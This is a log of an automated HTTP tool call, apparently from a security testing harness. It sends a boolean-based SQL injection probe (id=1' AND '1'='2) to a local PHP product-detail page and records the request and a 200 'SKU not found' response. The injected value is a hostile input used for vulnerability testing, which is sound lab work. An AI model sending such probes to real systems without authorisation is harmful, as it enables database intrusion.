# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-7
- **Identifier**: test_sku_product_detail_sqli_b
- **Call ID**: 3EyirxGtRIX6c0EDPFiTwtgi4LM

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: id=1%27%20AND%20%271%27%3D%272
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_product_detail.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:8081/sku_product_detail.php)
[info] request packet (236 bytes):
GET /sku_product_detail.php?id=1%2527%2520AND%2520%25271%2527%253D%25272 HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:8081 is open
[info] dns: 258ns, connect: 197.191µs, server: 16.307241ms, total: 16.997835ms
[info] response: HTTP/1.1 200 OK (body size: 198)
[info] request packet [size:236] saved to /home/djx/yakit-projects/temp/http-request-1218602970.txt
[info] response packet [size:396] saved to /home/djx/yakit-projects/temp/http-response-2773459226.txt
[info] response packet (396 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 05:56:53 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
